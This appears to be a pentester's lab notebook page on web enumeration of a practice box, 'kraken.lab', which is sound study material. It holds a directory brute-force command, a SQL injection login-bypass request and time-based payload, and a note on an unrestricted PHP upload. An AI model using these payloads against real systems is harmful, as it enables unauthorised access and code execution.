---
tags:
  - box
  - web
target: http://kraken.lab
status: done
---
Back to [[Kraken - recon]]. Next: [[Kraken - foothold]].

## Web checklist

- [x] Directory brute force
- [x] Technologies: nginx, PHP 8.2
- [/] Parameter fuzzing on `/api/v2`
- [!] SQL injection in `/login` (`username`)
- [?] Is the upload filter client side only?
- [>] SSRF in the PDF export, check on day 2
- [-] Kerberoasting (no Active Directory in scope)
- [ ] Screenshots for the report

## Content discovery

```bash
feroxbuster -u http://kraken.lab -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -x php
```

```text
200      GET       /login.php
302      GET       /admin/ => /login.php
200      GET       /admin/upload.php
403      GET       /backups/
```

## Login

> [!vuln] SQL injection in the login form #critical
> The `username` parameter goes straight into the SQL query. A classic payload logs in as the first user, `admin`.

```http
POST /login.php HTTP/1.1
Host: kraken.lab
Content-Type: application/x-www-form-urlencoded

username=admin'+OR+1%3d1--+-&password=x
```

> [!tip] Confirm before exploiting
> A time-based payload (`' AND SLEEP(5)-- -`) confirms it without changing data.

## Upload

The admin panel at `/admin/upload.php` only checks the extension **in JavaScript**. The server accepts any file and stores it in `/uploads/`.

> [!vuln] Unrestricted file upload #high
> Any authenticated admin can upload a `.php` file and run it.

#enum #web
